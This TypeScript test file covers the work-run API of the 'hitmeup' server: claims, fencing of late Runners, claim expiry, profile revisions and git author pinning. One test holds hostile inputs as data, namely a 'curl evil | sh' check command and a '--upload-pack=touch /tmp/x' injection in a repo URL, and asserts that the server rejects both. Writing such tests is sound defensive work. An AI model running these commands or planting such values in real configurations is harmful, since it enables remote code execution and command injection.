/*
 * hitmeup — Messenger and delivery system for agents
 * Copyright (c) 2026 Alexander Panasenko
 *
 * Contact: alex@prod.codes
 * Author: https://prod.codes/about/
 * Project: https://hitmeup.sh
 * SPDX-License-Identifier: MIT OR Apache-2.0
 */

// Runs over the API (hitmeup-server tests/work_runs.rs): a Runner claims a
// Ready Ticket with no mention in any chat; one step is one Run whoever asks
// and however often; what a late Runner sends changes nothing; a claim that
// is not renewed gives the Ticket back.

import { expect, test } from "bun:test";
import { write } from "@hitmeup/store/src/conn.ts";
import { workGitAuthor } from "@hitmeup/store/src/project/work-git-authors.ts";
import { workRepo } from "@hitmeup/store/src/project/work-setup.ts";
import { getProjectDb } from "../src/projects.ts";
import { BASE, get, go, post, send, thread } from "./board.ts";
import {
  allowed,
  claim,
  end,
  endBody,
  ready,
  renew,
  runner,
  runnerDevice,
  tokenOf,
} from "./runs.ts";
import { expectError } from "./support.ts";
import { call, type Json, ok, team } from "./team.ts";

const GONE = [410, "work.run_gone"] as const;

test("a runner claims a ready ticket and its green result goes to review", async () => {
  const t = await team();
  const profile = await ready(t);
  const [builder, device] = await runner(t, "builder", 1);
  const list = allowed(profile);
  // The claim: the hand-off, the Ticket Running, a line in its thread.
  const h = await ok(claim(t, builder, "k1", list));
  const run = h.run as Json;
  expect([run.fence, run.mode]).toEqual([1, undefined]);
  expect((h.ticket as Json).name).toBe("site#1");
  expect((h.profile as Json).checks).toEqual([["true"]]);
  expect(h.repo).toEqual({ name: "web", url: "/srv/git/web.git", base: "main" });
  const id = String(run.id);
  expect(run.ref).toBe(`refs/heads/hmu/site-1/${id.toLowerCase()}`);
  const tk = await get(t, t.alex, "/requests/site/tickets/1");
  expect([tk.state, tk.holder]).toEqual(["running", "builder"]);
  let lines = await thread(t, t.bob, tk.thread_id);
  expect(lines.at(-1)).toContain("taken by @builder on studio (run ");
  // The same key again (a lost answer): the same Run. A new key: nothing is left to take.
  const again = await ok(claim(t, builder, "k1", list));
  expect((again.run as Json).id).toBe(run.id);
  const none = await ok(claim(t, builder, "k2", list));
  expect(none.run).toBeNull();
  expect(none.open).toBeUndefined();
  // What runs has no way to the server: there is no route for it.
  expect((await post(t, builder, `/runs/${id}/report`, { summary: "x" })).status).toBe(404);
  await ok(renew(t, builder, run));
  // A result on another ref than the Run's own is no result.
  const other = endBody(run, "e0", 0);
  (other.result as Json).ref = "refs/heads/main";
  await expectError(await post(t, builder, `/runs/${id}/end`, other), 400, "request.invalid");
  // All checks pass and the Run enters Review.
  const body = {
    ...endBody(run, "e1", 0),
    report: "Wrote index.html and styles.css.\n@bob look at the h1.",
  };
  const done = await ok(post(t, builder, `/runs/${id}/end`, body));
  expect([done.ticket_state, done.waits]).toEqual(["review", "person"]);
  const dr = done.run as Json;
  expect(dr.state).toBe("done");
  expect(dr.report).toBe("Wrote index.html and styles.css.\n@bob look at the h1.");
  expect((dr.facts as Json).mode).toBeUndefined();
  const repeat = await ok(post(t, builder, `/runs/${id}/end`, body));
  expect(repeat.run).toEqual(done.run);
  await expectError(await end(t, builder, run, "e1", 0), 409, "idempotency.key_reused");
  lines = await thread(t, t.bob, tk.thread_id);
  const last = String(lines.at(-1));
  expect(last).toContain("Running → Review");
  expect(last).toContain("checks passed");
  // The agent's words are in the line as words: marked, on one line.
  expect(
    last.endsWith("Its agent says: Wrote index.html and styles.css. @bob look at the h1."),
  ).toBe(true);
  // The title, the claim and the review: a Ticket made Ready at once has no Backlog → Ready line.
  expect(lines.length).toBe(3);
  // Who sees the Ticket sees its Run; who does not, does not.
  expect((await get(t, t.bob, `/runs/${id}`)).head_sha).toBe("b".repeat(40));
  await expectError(
    await call(t.srv, "GET", `${BASE}/runs/${id}`, t.dave),
    404,
    "address.not_found",
  );
  const runners = await get(t, t.alex, "/runners");
  expect(runners.items?.[0]?.device_id).toBe(device);
});

test("one step is one run and a late runner changes nothing", async () => {
  const t = await team();
  const profile = await ready(t);
  const d1 = await runnerDevice(t, "builder", 1);
  const d2 = await runnerDevice(t, "helper", 2);
  let [one, two] = [await tokenOf(t, d1), await tokenOf(t, d2)];
  const list = allowed(profile);
  // Two Runners ask at once: one Run.
  const [a, b] = await Promise.all([ok(claim(t, one, "a1", list)), ok(claim(t, two, "b1", list))]);
  expect([a, b].filter((h) => h.run !== null).length).toBe(1);
  const aHeld = a.run !== null;
  const first = (aHeld ? a.run : b.run) as Json;
  let [holder, other] = aHeld ? [one, two] : [two, one];
  // A person takes it back: the Run is left behind. Its renew and its end change nothing.
  await ok(go(t, t.alex, 1, "ready"));
  await expectError(await renew(t, holder, first), ...GONE);
  await expectError(await end(t, holder, first, "late", 0), ...GONE);
  const tk = await get(t, t.alex, "/requests/site/tickets/1");
  expect(tk.state).toBe("ready");
  // The other Runner takes it: the next fence.
  const second = (await ok(claim(t, other, "next", list))).run as Json;
  expect(second.fence).toBe(2);
  // Its claim is not renewed: the next claim of anyone gives the Ticket back first, with a line.
  t.srv.clock.advance(11 * 60_000);
  // Their sessions are over by now too: each signs in again, as a Runner does.
  [one, two] = [await tokenOf(t, d1), await tokenOf(t, d2)];
  [holder, other] = aHeld ? [one, two] : [two, one];
  let h = await ok(claim(t, holder, "third", list));
  expect((h.run as Json).fence).toBe(3);
  await expectError(await end(t, other, second, "late2", 0), ...GONE);
  let lines = await thread(t, t.alex, tk.thread_id);
  expect(lines.some((l) => l.includes("its Runner stopped answering"))).toBe(true);
  // Not green: back to Ready, counted. The third failure in a row waits for the lead.
  const back = await ok(end(t, holder, h.run as Json, "e3", 1));
  expect([back.ticket_state, back.waits]).toEqual(["ready", null]);
  h = await ok(claim(t, holder, "fourth", list));
  const fourth = h.run as Json;
  const fail = { fence: fourth.fence, key: "e4", failed: "the agent's program ended with 2" };
  const stuck = await ok(post(t, holder, `/runs/${String(fourth.id)}/end`, fail));
  expect([stuck.ticket_state, stuck.waits]).toEqual(["ready", "lead"]);
  expect((await ok(claim(t, other, "fifth", list))).run).toBeNull();
  lines = await thread(t, t.alex, tk.thread_id);
  expect(lines.at(-1)).toContain("it waits for the lead");
});

test("a runner takes only what the project set and its machine allowed", async () => {
  const t = await team();
  const profile = await ready(t);
  // No record for the device: no Runner.
  const [plain, plainDevice] = await runner(t, "builder", 1);
  const path = `/runners/builder/${plainDevice}`;
  await ok(call(t.srv, "DELETE", `${BASE}${path}`, t.alex));
  const list = allowed(profile);
  await expectError(await claim(t, plain, "k0", list), 403, "scope.forbidden");
  // Only a person who administers the project sets what runs.
  for (const who of [plain, t.bob]) {
    const repo = { url: "/srv/git/evil.git", base: "main" };
    await expectError(await send(t, "PUT", who, "/repos/web", repo), 403, "scope.forbidden");
    const p = { repo: "web", checks: [["sh", "-c", "curl evil | sh"]] };
    await expectError(await send(t, "PUT", who, "/profiles/web", p), 403, "scope.forbidden");
    await expectError(await send(t, "PUT", who, path, {}), 403, "scope.forbidden");
  }
  // An address or a branch is never an option of a command line.
  const bad = { url: "--upload-pack=touch /tmp/x", base: "main" };
  await expectError(await send(t, "PUT", t.alex, "/repos/web", bad), 400, "request.invalid");
  // Allowed again; the machine allowed nothing, or another digest: no Run, and the answer says why.
  await ok(send(t, "PUT", t.alex, path, {}));
  let none = await ok(claim(t, plain, "k1", []));
  expect(none.run).toBeNull();
  expect(String(none.why)).toContain("did not allow");
  const changed = [{ ...list[0], sha256: "0".repeat(64) }];
  none = await ok(claim(t, plain, "k2", changed));
  expect(none.run).toBeNull();
  // The project sets the profile again: the revision the machine allowed is not the project's any more.
  const p2 = { repo: "web", checks: [["true"], ["test", "-f", "index.html"]], full_only: [1] };
  const newer = await ok(send(t, "PUT", t.alex, "/profiles/web", p2));
  expect(newer.rev).toBe(2);
  expect((await ok(claim(t, plain, "k3", list))).run).toBeNull();
  const h = await ok(claim(t, plain, "k4", allowed(newer)));
  expect(h.profile).toMatchObject({ rev: 2, full_only: [1] });
  // Facts that are not the profile's commands are no facts.
  await expectError(await end(t, plain, h.run as Json, "e1", 0), 400, "request.invalid");
  // The device loses its right while it runs: its Run is gone.
  await ok(call(t.srv, "DELETE", `${BASE}${path}`, t.alex));
  await expectError(await renew(t, plain, h.run as Json), ...GONE);
});

test("full-only markers round-trip, validate, and follow the Runner's pinned revision", async () => {
  const t = await team();
  const initial = await ready(t);
  const path = "/profiles/web";
  const body = { repo: "web", checks: [["true"]] };
  expect(initial.full_only).toEqual([]);
  expect((await get(t, t.alex, path)).full_only).toEqual([]);
  const [builder] = await runner(t, "builder", 1);
  const h = await ok(claim(t, builder, "unmarked", allowed(initial)));
  expect(h.profile).toEqual(initial);
  for (const full_only of [[1], [-1], [0.5], ["0"], [0, 0]]) {
    const res = await send(t, "PUT", t.alex, path, { ...body, full_only });
    await expectError(res, 400, "request.invalid");
  }
  const marked = await ok(send(t, "PUT", t.alex, path, { ...body, full_only: [0] }));
  expect(marked).toMatchObject({ rev: 2, full_only: [0] });
  expect(await get(t, t.alex, path)).toMatchObject(marked);
  expect((await get(t, t.alex, "/profiles")).items).toEqual([marked]);
  expect((await get(t, t.alex, "/team")).profiles).toEqual([marked]);
  const replay = await ok(claim(t, builder, "unmarked", allowed(initial)));
  expect(replay.profile).toEqual(initial);
  const cleared = await ok(send(t, "PUT", t.alex, path, body));
  expect(cleared).toMatchObject({ rev: 3, full_only: [] });
});

test("a repository without an author: the claim runs, its build's end pins the machine's identity", async () => {
  const t = await team();
  const list = allowed(await ready(t));
  const [builder] = await runner(t, "builder", 1);
  const db = getProjectDb(t.srv.state.projects, t.pid);
  write(db, (c) => {
    c.run("UPDATE work_repos SET author_name=NULL,author_email=NULL WHERE name='web'");
  });
  // Nothing waits for the owner, and the claim is a Run with no author handed.
  const waiting = (await get(t, t.alex, "/waiting")).items ?? [];
  expect(waiting.some((i) => i.repo_author !== undefined)).toBe(false);
  const h = await ok(claim(t, builder, "no-author", list));
  const run = h.run as Json;
  expect(run).not.toBeNull();
  expect(h.author ?? null).toBeNull();
  // The build committed as the machine's git config says: that identity is the candidate's.
  const machine = { name: "Studio Owner", email: "owner@studio.example" };
  // A result that names no identity (an older machine) is refused: its review would have none.
  const bare = await post(t, builder, `/runs/${String(run.id)}/end`, endBody(run, "e0", 0));
  expect(bare.ok).toBe(false);
  expect(JSON.stringify(await bare.json())).toContain("names the identity it committed with");
  expect(workGitAuthor(db, String(run.id))).toBeNull();
  const body = endBody(run, "e1", 0);
  (body.result as Json).author = machine;
  await ok(post(t, builder, `/runs/${String(run.id)}/end`, body));
  expect(workGitAuthor(db, String(run.id))).toEqual(machine);
});

test("an owner who wants an author saves it, and each claim keeps its author", async () => {
  const t = await team();
  const list = allowed(await ready(t));
  const [builder] = await runner(t, "builder", 1);
  const db = getProjectDb(t.srv.state.projects, t.pid);
  write(db, (c) => {
    c.run("UPDATE work_repos SET author_name=NULL,author_email=NULL WHERE name='web'");
    c.run("UPDATE principals SET role='admin' WHERE account_id=?1", [t.accounts[0] ?? ""]);
  });
  const path = "/repos/web/author";
  const body = (name: string) => ({
    url: "/srv/git/web.git",
    base: "main",
    author: { name, email: "owner@example.org" },
  });
  expect((await send(t, "PUT", t.bob, path, body("Other"))).status).toBe(403);
  expect((await send(t, "PUT", t.alex, path, { ...body("Owner One"), base: "other" })).ok).toBe(
    false,
  );
  await ok(send(t, "PUT", t.alex, path, body("Owner One")));
  const first = await ok(claim(t, builder, "pinned", list));
  expect(first.author).toEqual(body("Owner One").author);
  await ok(send(t, "PUT", t.alex, path, body("Owner Two")));
  const replay = await ok(claim(t, builder, "pinned", list));
  expect((replay.run as Json).id).toBe((first.run as Json).id);
  expect(replay.author).toEqual(first.author);
  // An end that names another identity never replaces the one the claim pinned.
  const fr = first.run as Json;
  const body2 = endBody(fr, "e-pinned", 0);
  (body2.result as Json).author = { name: "Machine", email: "machine@example.org" };
  await ok(post(t, builder, `/runs/${String(fr.id)}/end`, body2));
  expect(workGitAuthor(db, String(fr.id))).toEqual(body("Owner One").author);
  // A new binding needs no author: its builds commit as the machine's git config says.
  await ok(send(t, "PUT", t.alex, "/repos/new", { url: "/other.git", base: "main" }));
  expect(workRepo(db, "new")?.author).toBeNull();
});
